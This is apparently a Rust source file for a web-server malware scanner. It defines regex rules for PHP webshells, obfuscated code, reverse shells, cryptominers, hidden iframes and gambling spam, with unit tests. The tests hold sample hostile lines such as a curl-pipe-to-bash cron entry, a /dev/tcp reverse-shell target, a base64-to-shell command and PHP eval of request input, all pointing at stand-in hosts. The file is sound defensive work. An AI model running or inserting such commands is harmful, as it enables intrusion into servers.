//! Aturan deteksi. Untuk menambah aturan, tambahkan satu baris di tabel yang sesuai
//! dan satu contoh pemicu di tes `setiap_aturan_punya_contoh`.
//!
//! Crate `regex` tidak punya lookaround dan backreference, tetapi waktunya linear, sehingga
//! file jebakan tidak bisa membuat pemindai macet. Awalan yang hanya jadi pembatas
//! ditulis di luar grup `(?P<m>...)`; grup itu menandai awal temuan yang sebenarnya.

use crate::laporan::Tingkat::{self, *};
use regex::bytes::{Regex, RegexBuilder};
use std::sync::LazyLock;

pub enum Pola {
    Re(Regex),
    /// Pencari buatan sendiri: mengembalikan rentang temuan pertama mulai dari posisi tertentu.
    Fungsi(fn(&[u8], usize) -> Option<(usize, usize)>),
}

pub struct Aturan {
    pub tingkat: Tingkat,
    pub nama: &'static str,
    /// Kata kunci murah yang pasti ada bila aturan cocok; regex berat hanya jalan bila ini kena.
    pub syarat: Option<Regex>,
    pub pola: Pola,
}

pub struct Cocok {
    pub jumlah: usize,
    pub awal: usize,
    pub akhir: usize,
}

const MAKS_HITUNG: usize = 1000;

impl Aturan {
    pub fn cari(&self, teks: &[u8]) -> Option<Cocok> {
        if let Some(s) = &self.syarat {
            if !s.is_match(teks) {
                return None;
            }
        }
        let mut hasil: Option<Cocok> = None;
        let mut catat = |awal: usize, akhir: usize| {
            let h = hasil.get_or_insert(Cocok { jumlah: 0, awal, akhir });
            h.jumlah += 1;
            h.jumlah < MAKS_HITUNG
        };
        match &self.pola {
            Pola::Re(re) => {
                for c in re.captures_iter(teks) {
                    let utuh = c.get(0).unwrap();
                    let awal = c.name("m").map_or(utuh.start(), |m| m.start());
                    if !catat(awal, utuh.end()) {
                        break;
                    }
                }
            }
            Pola::Fungsi(f) => {
                let mut pos = 0;
                while let Some((a, b)) = f(teks, pos) {
                    pos = b.max(a + 1);
                    if !catat(a, b) {
                        break;
                    }
                }
            }
        }
        hasil
    }
}

/// Regex mode byte (tanpa Unicode), karena file malware sering bukan UTF-8.
pub fn re(pola: &str) -> Regex {
    RegexBuilder::new(pola)
        .unicode(false)
        .size_limit(64 << 20)
        .dfa_size_limit(16 << 20)
        .build()
        .unwrap_or_else(|e| panic!("regex bawaan salah: {pola}: {e}"))
}

fn a(tingkat: Tingkat, nama: &'static str, syarat: &str, pola: &str) -> Aturan {
    let syarat = (!syarat.is_empty()).then(|| re(&format!("(?i){syarat}")));
    Aturan { tingkat, nama, syarat, pola: Pola::Re(re(pola)) }
}

fn f(
    tingkat: Tingkat,
    nama: &'static str,
    syarat: &str,
    fungsi: fn(&[u8], usize) -> Option<(usize, usize)>,
) -> Aturan {
    let syarat = (!syarat.is_empty()).then(|| re(&format!("(?i){syarat}")));
    Aturan { tingkat, nama, syarat, pola: Pola::Fungsi(fungsi) }
}

// ------------------------------------------------------------------ potongan pola
const IN: &str = r"\$_(?:GET|POST|REQUEST|COOKIE|SERVER|FILES)\b";
/// Bukan bagian dari nama lain, method (`->exec`), static (`::exec`), atau variabel.
const BATAS: &str = r"(?:^|[^\w>:$])";
const EXEC: &str = r"(?:^|[^\w>:$])(?P<m>(?i:eval|assert|system|exec|shell_exec|passthru|popen|proc_open|pcntl_exec|create_function)\s*\()";
const DEC: &str = r"(?i:base64_decode|gzinflate|gzuncompress|gzdecode|str_rot13|convert_uudecode|hex2bin|strrev)\s*\(";
const JUDOL: &str = r"(?i:slot[\s_-]?gacor|slot[\s_-]?online|slot[\s_-]?(?:777|88|dana|pulsa|thailand|qris)|situs[\s_-]?slot|judi[\s_-]?(?:online|bola|slot)|togel|maxwin|sbobet|rtp[\s_-]?(?:live|slot)|pragmatic[\s_-]?play|scatter[\s_-]?hitam|gates[\s_-]of[\s_-]olympus)";
const K_JUDOL: &str = "slot|judi|togel|maxwin|sbobet|rtp|pragmatic|scatter|gates";
const SHELL: &str = r"(?i)FilesMan|WSOsetcookie|\bc99sh|r57shell|\bb374k|IndoXploit|AnonymousFox|Gecko[ _-]?Shell|ALFA_DATA|alfa[ _-]?team|\bphpspy\b|\bweevely|marijuana shell|\bp0wny|mini[ _-]?shell|Tiny File Manager|0byt3m1n1";
const REV_SHELL: &str = r"/dev/tcp/|/bin/(?:ba|da)?sh\s+-i\b";

// ------------------------------------------------------------------ tabel aturan
/// Kode sumber di folder web.
pub static KODE: LazyLock<Vec<Aturan>> = LazyLock::new(|| {
    vec![
        a(Tinggi, "eksekusi-dari-input", r"\$_", &format!(r"{EXEC}[^;]{{0,120}}?{IN}")),
        a(Tinggi, "input-dipakai-jadi-fungsi", r"\$_",
          r"\$_(?:GET|POST|REQUEST|COOKIE)\s*(?:\[[^\]\n]{1,60}\]|\{[^\}\n]{1,60}\})\s*\("),
        a(Tinggi, "eval-kode-tersandi", "eval|assert|create_function",
          &format!(r"{BATAS}(?P<m>(?i:eval|assert|create_function)\s*\([^;]{{0,80}}?{DEC})")),
        a(Tinggi, "dekode-berlapis", "gzinflate|gzuncompress|gzdecode|str_rot13",
          r"(?i)(?:gzinflate|gzuncompress|gzdecode|str_rot13)\s*\(\s*(?:base64_decode|str_rot13|strrev|gzinflate)\s*\("),
        a(Tinggi, "include-dari-input", r"\$_",
          &format!(r"\b(?i:include|require)(?i:_once)?\s*\(?\s*{IN}")),
        a(Tinggi, "jalankan-kode-dari-url", "https?:",
          &format!(r#"{BATAS}(?P<m>(?i:(?:include|require)(?:_once)?\s*\(?|(?:eval|assert)\s*\([^;]{{0,60}}?file_get_contents\s*\()\s*['"](?i:https?:))"#)),
        f(Tinggi, "preg-replace-e", "preg_replace", cari_preg_replace_e),
        a(Tinggi, "reverse-shell", "/dev/tcp|/bin/",
          &format!(r"{REV_SHELL}|\bnc(?:at)?\s+-\w*e\s*/bin")),
        a(Tinggi, "nama-webshell-dikenal", "", SHELL),
        a(Tinggi, "jsp-aspx-shell", "getruntime|request",
          r"(?i)getRuntime\(\)\.exec\(\s*request\.getParameter|\beval\s*\(?\s*Request(?:\.Item)?\s*[\[\(]"),
        a(Sedang, "tulis-file-dari-input", r"\$_",
          &format!(r"(?i:file_put_contents|fwrite|fputs)\s*\([^;]{{0,160}}?{IN}")),
        a(Sedang, "kode-khusus-googlebot", "googlebot|bingbot",
          r"(?is)HTTP_USER_AGENT.{0,200}?(?:googlebot|bingbot)|(?:googlebot|bingbot).{0,200}?(?:file_get_contents|curl_init|readfile)"),
        a(Sedang, "string-hex-panjang", "", r"(?:\\x[0-9a-fA-F]{2}){12,}"),
        a(Sedang, "rangkaian-chr", "chr", r"(?i)(?:chr\s*\(\s*\d+\s*\)\s*\.\s*){5,}"),
        f(Sedang, "base64-sangat-panjang", "", cari_base64_panjang),
        a(Sedang, "spam-judi-online", K_JUDOL, JUDOL),
        a(Rendah, "fungsi-perintah-sistem", "shell_exec|passthru|popen|proc_open|pcntl_exec",
          &format!(r"{BATAS}(?P<m>(?i:shell_exec|passthru|proc_open|popen|pcntl_exec)\s*\()")),
    ]
});

/// Isi baris tabel database.
pub static DB: LazyLock<Vec<Aturan>> = LazyLock::new(|| {
    vec![
        a(Tinggi, "kode-php-di-database", r"<\?", r"(?i)<\?php\b|<\?=\s*[\$`\w]"),
        a(Tinggi, "eval-kode-tersandi", "eval|assert",
          &format!(r"\b(?i:eval|assert)\s*\([^;]{{0,80}}?(?:{DEC}|\b(?i:atob)\s*\()")),
        a(Tinggi, "eksekusi-dari-input", r"\$_", &format!(r"{EXEC}[^;]{{0,120}}?{IN}")),
        a(Tinggi, "nama-webshell-dikenal", "", SHELL),
        a(Tinggi, "payload-base64", "", r"PD9waHA|ZXZhbCg|PHNjcmlwd"),
        a(Tinggi, "php-dalam-hex", "", r"(?i)3C3F706870"),
        a(Tinggi, "js-tersamar", "fromcharcode|unescape|eval",
          r"(?i)String\.fromCharCode\s*\((?:\s*\d+\s*,){10,}|document\.write\s*\(\s*unescape|\beval\s*\(\s*function\s*\(\s*p\s*,\s*a\s*,\s*c"),
        a(Tinggi, "iframe-tersembunyi", "<iframe",
          r#"(?i)<iframe\b[^>]{0,300}?(?:(?:width|height)\s*=\s*["']?[01](?:px)?(?:[^\w%]|$)|display\s*:\s*none|visibility\s*:\s*hidden)"#),

        a(Tinggi, "tautan-judi-online", K_JUDOL,
          &format!(r"(?i:<a\b|https?:)[^<>]{{0,200}}?>?[^<]{{0,100}}?{JUDOL}|{JUDOL}[^<]{{0,100}}?(?i:https?:)")),
        a(Sedang, "spam-judi-online", K_JUDOL, JUDOL),
        a(Sedang, "tautan-disembunyikan", "style",
          r#"(?is)style\s*=\s*["'][^"'>]{0,200}?(?:display\s*:\s*none|(?:left|top|text-indent)\s*:\s*-\d{3,}px)[^>]{0,200}>.{0,300}?<a\b"#),
        a(Sedang, "script-dari-luar", "<script",
          r#"(?i)<script\b[^>]{0,200}?src\s*=\s*["']?(?:https?:)?//[^\s"'>]+"#),
        a(Sedang, "xss-event-handler", "onerror|onload|onfocus|ontoggle|onmouseover",
          r"(?i)<(?:img|svg|body|video|input|details)\b[^>]{0,200}?\bon(?:error|load|focus|toggle|mouseover)\s*="),
        a(Rendah, "tag-script", "", r"(?i)<script\b"),
    ]
});

/// Satu regex penyaring untuk seluruh tabel DB: baris yang tidak kena pasti bersih.
pub static SARING_DB: LazyLock<Regex> = LazyLock::new(|| {
    re(&format!(
        r"(?i)<\?|eval|assert|\$_|pd9waha|zxzhbcg|phnjcmlwd|3c3f706870|fromcharcode|unescape|<iframe|{K_JUDOL}|style|<script|onerror|onload|onfocus|ontoggle|onmouseover|filesman|wsosetcookie|c99sh|r57shell|b374k|indoxploit|anonymousfox|gecko|alfa|phpspy|weevely|marijuana|p0wny|mini[ _-]?shell|tiny file|0byt3m1n1"
    ))
});

/// Trigger, event, procedure, dan function.
pub static RUTIN: LazyLock<Vec<Aturan>> = LazyLock::new(|| {
    vec![
        a(Tinggi, "rutin-menulis-file", "", r"(?i)\bINTO\s+(?:OUTFILE|DUMPFILE)\b"),
        a(Tinggi, "rutin-perintah-sistem", "", r"(?i)\bsys_(?:exec|eval)\b|lib_mysqludf"),
        a(Tinggi, "rutin-ubah-hak-akses", "",
          r"(?i)\bGRANT\s+[\w\s,]+\s+ON\b|\b(?:CREATE|ALTER)\s+USER\b"),
        a(Sedang, "rutin-baca-file", "", r"(?i)\bLOAD_FILE\s*\("),
        a(Sedang, "rutin-sql-dinamis", "", r"(?i)\bPREPARE\s+\w+\s+FROM\b"),
        a(Sedang, "rutin-ubah-akun", "",
          r"(?i)\b(?:INSERT\s+INTO|UPDATE|REPLACE\s+INTO)\s+`?\w*(?:user|admin|akun|pengguna|login|role)\w*"),
    ]
});

/// Cron, systemd, dan skrip yang jalan otomatis.
pub static JADWAL: LazyLock<Vec<Aturan>> = LazyLock::new(|| {
    vec![
        a(Tinggi, "unduh-lalu-jalankan", "",
          r"(?i)\b(?:curl|wget|fetch|lwp-download)\b[^\n]{0,300}\|\s*(?:sudo\s+)?(?:ba|da|z)?sh\b|\b(?:curl|wget)\b[^\n]{0,300}(?:;|&&)\s*(?:chmod\s+\S+|(?:ba)?sh)\s"),
        a(Tinggi, "base64-ke-shell", "", r"(?i)base64\s+(?:-d|--decode)\b[^\n]{0,200}\|"),
        a(Tinggi, "reverse-shell", "", &format!(r"{REV_SHELL}|\bnc(?:at)?\s+-\w*e\b")),
        a(Tinggi, "penambang-kripto", "",
          r"(?i)xmrig|kinsing|kdevtmpfsi|stratum\+tcp|minerd\b|cryptonight"),
        a(Sedang, "jalan-dari-folder-temp", "",
          r"(?m)(?:^|[\s=;&|])(?P<m>(?:/tmp|/var/tmp|/dev/shm)/\S+)"),
        a(Sedang, "php-eval-baris-perintah", "", r"\bphp\s+-r\b"),
    ]
});

/// .htaccess, .user.ini, dan sejenisnya.
pub static KONFIG: LazyLock<Vec<Aturan>> = LazyLock::new(|| {
    vec![
        a(Tinggi, "php-lewat-ekstensi-lain", "",
          r"(?im)^\s*(?:AddType|AddHandler)\s[^\n]*php[^\n]*\.(?:jpe?g|png|gif|ico|txt|pdf|css|html?)\b"),
        a(Sedang, "handler-php-dipaksa", "", r"(?im)^\s*SetHandler\s[^\n]*php[^\n]*"),
        a(Sedang, "auto-prepend-append", "",
          r"(?im)^[^#;\n]*\bauto_(?:prepend|append)_file\b[^\n]+"),
        a(Sedang, "alihkan-berdasar-bot", "",
          r"(?i)HTTP_(?:USER_AGENT|REFERER)[^\n]*(?:google|bing|yahoo)"),
        a(Sedang, "spam-judi-online", "", JUDOL),
    ]
});

/// Nama fungsi berbahaya sebagai string, dipakai untuk mendeteksi "ba"."se64_decode".
pub static NAMA_FUNGSI: LazyLock<Regex> = LazyLock::new(|| {
    re(r#"(?i)['"](?:eval|assert|system|shell_exec|passthru|base64_decode|gzinflate|create_function)['"]"#)
});

// ------------------------------------------------------------------ pencari khusus
/// preg_replace dengan pengubah /e, yang menjalankan hasil penggantian sebagai kode PHP.
fn cari_preg_replace_e(teks: &[u8], dari: usize) -> Option<(usize, usize)> {
    static P: LazyLock<Regex> =
        LazyLock::new(|| re(r#"preg_replace\s*\(\s*(?:'([^'\n]{2,200})'|"([^"\n]{2,200})")"#));
    for c in P.captures_iter(teks.get(dari..)?) {
        let isi = c.get(1).or(c.get(2)).unwrap().as_bytes();
        let tutup = match isi[0] {
            b'(' => b')',
            b'[' => b']',
            b'{' => b'}',
            b'<' => b'>',
            d if d.is_ascii_alphanumeric() || d.is_ascii_whitespace() || d == b'\\' => continue,
            d => d,
        };
        let Some(p) = isi.iter().rposition(|&x| x == tutup).filter(|&p| p > 0) else { continue };
        let ubah = &isi[p + 1..];
        if ubah.contains(&b'e') && ubah.iter().all(u8::is_ascii_alphabetic) {
            let m = c.get(0).unwrap();
            return Some((dari + m.start(), dari + m.end()));
        }
    }
    None
}

/// String berkutip berisi minimal 2000 karakter base64.
fn cari_base64_panjang(teks: &[u8], dari: usize) -> Option<(usize, usize)> {
    let kutip = |x: u8| x == b'\'' || x == b'"';
    let mut i = dari;
    while i < teks.len() {
        if !kutip(teks[i]) {
            i += 1;
            continue;
        }
        let mut j = i + 1;
        while j < teks.len() && (teks[j].is_ascii_alphanumeric() || matches!(teks[j], b'+' | b'/')) {
            j += 1;
        }
        let panjang = j - i - 1;
        let mut k = j;
        while k < teks.len() && k < j + 2 && teks[k] == b'=' {
            k += 1;
        }
        if panjang >= 2000 && k < teks.len() && kutip(teks[k]) {
            return Some((i, k + 1));
        }
        i = j;
    }
    None
}

// ------------------------------------------------------------------ penyamaran
/// Buang komentar /* */ dan sambungan string ('ev'.'al') yang dipakai menyamarkan kode.
/// Jumlah baris dipertahankan supaya nomor baris tetap benar.
pub fn normalkan(teks: &[u8]) -> Vec<u8> {
    static KOMENTAR: LazyLock<Regex> = LazyLock::new(|| re(r"(?s)/\*.*?\*/"));
    static SAMBUNG: LazyLock<Regex> = LazyLock::new(|| re(r#"'\s*\.\s*'|"\s*\.\s*""#));
    let sisakan_baris = |c: &regex::bytes::Captures| -> Vec<u8> {
        vec![b'\n'; c[0].iter().filter(|&&x| x == b'\n').count()]
    };
    let mut t = KOMENTAR.replace_all(teks, sisakan_baris).into_owned();
    // Dibatasi supaya file jebakan tidak membuat putaran tanpa akhir.
    for _ in 0..20 {
        if !SAMBUNG.is_match(&t) {
            break;
        }
        t = SAMBUNG.replace_all(&t, sisakan_baris).into_owned();
    }
    t
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashSet;

    fn kena(tabel: &[Aturan], teks: &[u8]) -> HashSet<&'static str> {
        tabel.iter().filter(|r| r.cari(teks).is_some()).map(|r| r.nama).collect()
    }

    fn uji_tabel(tabel: &[Aturan], contoh: &[(&str, &str)]) {
        for (nama, teks) in contoh {
            assert!(kena(tabel, teks.as_bytes()).contains(nama), "{nama} tidak kena: {teks}");
        }
        for r in tabel {
            assert!(contoh.iter().any(|(n, _)| *n == r.nama), "aturan {} belum punya contoh", r.nama);
        }
    }

    #[test]
    fn setiap_aturan_punya_contoh() {
        let b64 = format!("$a='{}==';", "QUJD".repeat(600));
        uji_tabel(&KODE, &[
            ("eksekusi-dari-input", r#"System ( trim($_POST["a"]));"#),
            ("eksekusi-dari-input", "@eval(\n  $_REQUEST['a'])"),
            ("input-dipakai-jadi-fungsi", r#"$_GET["f"]($x);"#),
            ("eval-kode-tersandi", r#"eval(base64_decode("eA=="));"#),
            ("dekode-berlapis", r#"gzinflate( base64_decode("eA=="))"#),
            ("include-dari-input", r#"include_once($_GET["p"]);"#),
            ("jalankan-kode-dari-url", r#"include "https://contoh.test/a.txt";"#),
            ("jalankan-kode-dari-url", r#"eval("?>".file_get_contents("https://contoh.test/a"));"#),
            ("preg-replace-e", r#"preg_replace("/.*/e", $x, "")"#),
            ("preg-replace-e", r#"preg_replace('{.*}ie', $x, "")"#),
            ("reverse-shell", "/dev/tcp/contoh.test/1"),
            ("nama-webshell-dikenal", "Gecko Shell"),
            ("jsp-aspx-shell", r#"Runtime.getRuntime().exec(request.getParameter("c"))"#),
            ("tulis-file-dari-input", r#"file_put_contents("a", $_POST["b"]);"#),
            ("kode-khusus-googlebot", r#"$_SERVER["HTTP_USER_AGENT"], "Googlebot""#),
            ("string-hex-panjang", r"\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4A\x4B\x4C"),
            ("rangkaian-chr", "chr(1).chr(2).chr(3).chr(4).Chr(5).chr(6)"),
            ("base64-sangat-panjang", &b64),
            ("spam-judi-online", "SLOT GACOR"),
            ("fungsi-perintah-sistem", r#"$h = Popen("ls","r");"#),
        ]);
        uji_tabel(&DB, &[
            ("kode-php-di-database", "<?php echo 1;"),
            ("eval-kode-tersandi", "eval(atob('eA=='))"),
            ("eksekusi-dari-input", "system($_GET[1])"),
            ("nama-webshell-dikenal", "WSOsetcookie"),
            ("payload-base64", "PD9waHAgZWNobyAxOw=="),
            ("php-dalam-hex", "0x00003c3f70687020"),
            ("js-tersamar", "String.fromCharCode(1,2,3,4,5,6,7,8,9,10,11,12)"),
            ("iframe-tersembunyi", r#"<iframe src="//x.test" width="0"></iframe>"#),
            ("iframe-tersembunyi", "<iframe src=//x.test height=1>"),
            ("tautan-judi-online", r#"<a href="https://x.test">slot gacor</a>"#),
            ("spam-judi-online", "Dampak Judi Online"),
            ("tautan-disembunyikan", r#"<p style="left:-9999px"><a href="/x">"#),
            ("script-dari-luar", r#"<script src="//x.test/a.js">"#),
            ("xss-event-handler", r#"<IMG src=x OnError="a()">"#),
            ("tag-script", "<script>a()</script>"),
        ]);
        uji_tabel(&RUTIN, &[
            ("rutin-menulis-file", "select 1 into outfile '/x'"),
            ("rutin-perintah-sistem", "do sys_exec('x')"),
            ("rutin-ubah-hak-akses", "GRANT ALL PRIVILEGES ON *.* TO x"),
            ("rutin-baca-file", "LOAD_FILE('/x')"),
            ("rutin-sql-dinamis", "PREPARE s FROM @q"),
            ("rutin-ubah-akun", "UPDATE tb_users SET a=1"),
        ]);
        uji_tabel(&JADWAL, &[
            ("unduh-lalu-jalankan", "* * * * * root curl -s http://x.test/a | bash"),
            ("base64-ke-shell", "echo eA== | base64 -d | sh"),
            ("reverse-shell", "nc -e /x"),
            ("penambang-kripto", "/opt/xmrig"),
            ("jalan-dari-folder-temp", "*/5 * * * * /tmp/.x/run"),
            ("php-eval-baris-perintah", "php -r 'x'"),
        ]);
        uji_tabel(&KONFIG, &[
            ("php-lewat-ekstensi-lain", "x\n AddType application/x-httpd-php .jpg"),
            ("handler-php-dipaksa", "SetHandler application/x-httpd-php"),
            ("auto-prepend-append", "php_value auto_prepend_file /x"),
            ("alihkan-berdasar-bot", "RewriteCond %{HTTP_REFERER} google"),
            ("spam-judi-online", "togel"),
        ]);
    }

    #[test]
    fn saring_db_tidak_membuang_temuan() {
        // Setiap contoh yang kena aturan DB harus juga lolos penyaring gabungan.
        for t in ["<?= $x", "assert(strrev('x'))", "Exec($_POST[1])", "alfa_team", "ALFA_DATA", "b374k",
                  "phnjcmlwd PHNjcmlwd", "3c3F706870", "document.write(unescape(", "<IFRAME height='0'>",
                  "Gates of Olympus https://x.test", "STYLE='display:none'><a ", "<svg onload=x>", "mini-shell",
                  "Tiny File Manager", "p0wny", "0byt3m1n1", "weevely", "marijuana shell", "c99sh", "phpspy"] {
            assert!(!kena(&DB, t.as_bytes()).is_empty(), "contoh tidak kena aturan: {t}");
            assert!(SARING_DB.is_match(t.as_bytes()), "penyaring membuang: {t}");
        }
    }

    #[test]
    fn kode_wajar_tidak_kena() {
        let kode = br#"<?php /* evaluasi (nilai) */
            class M { function a($pdo,$ch){ $pdo->exec("SELECT ".$_POST['x']); DB::exec($_GET['x']); $r = curl_exec($ch);
            $s = preg_replace('/x/', 'a/e', $_POST['nama']); $n = $this->evaluate($_POST['n']);
            $q = base64_decode($_POST['ttd']); $f = glob('a/*'); require_once('config.php'); return trim($_POST['b']); } }"#;
        assert_eq!(kena(&KODE, kode), HashSet::new());
        assert_eq!(kena(&KODE, &normalkan(kode)), HashSet::new());
        assert_eq!(kena(&DB, b"(1,'evaluasi (baik)','<iframe width=\"100%\" height=\"10%\">','<b>x</b>')"), HashSet::new());
    }

    #[test]
    fn samaran_terbongkar_dan_baris_tetap() {
        assert_eq!(normalkan(b"\"ba\".\"se\" . \"64\""), b"\"base64\"");
        let n = normalkan(b"a/* 1\n2\n */b 'x'.\n'y'");
        assert_eq!(n, b"a\n\nb 'x\ny'");
        assert!(kena(&KODE, &normalkan(b"eval/*x*/(gzinflate/**/(base64_decode('')))")).contains("eval-kode-tersandi"));
    }

    #[test]
    fn iframe() {
        for t in ["<iframe src=x style='display:none'>", "<iframe height='1px' >", "<iframe></iframe><IFRAME width=0>"] {
            assert!(kena(&DB, t.as_bytes()).contains("iframe-tersembunyi"), "{t}");
        }
        for t in ["<iframe width=100%>", "<iframe width=\"1%\">", "<iframe height=10>", "<iframe src=x><p style='display:none'>"] {
            assert!(!kena(&DB, t.as_bytes()).contains("iframe-tersembunyi"), "{t}");
        }
    }

    #[test]
    fn hitungan_dan_posisi() {
        let c = KODE[0].cari(b"  system($_GET[1]); system($_GET[2]);").unwrap();
        assert_eq!((c.jumlah, c.awal), (2, 2));
    }
}
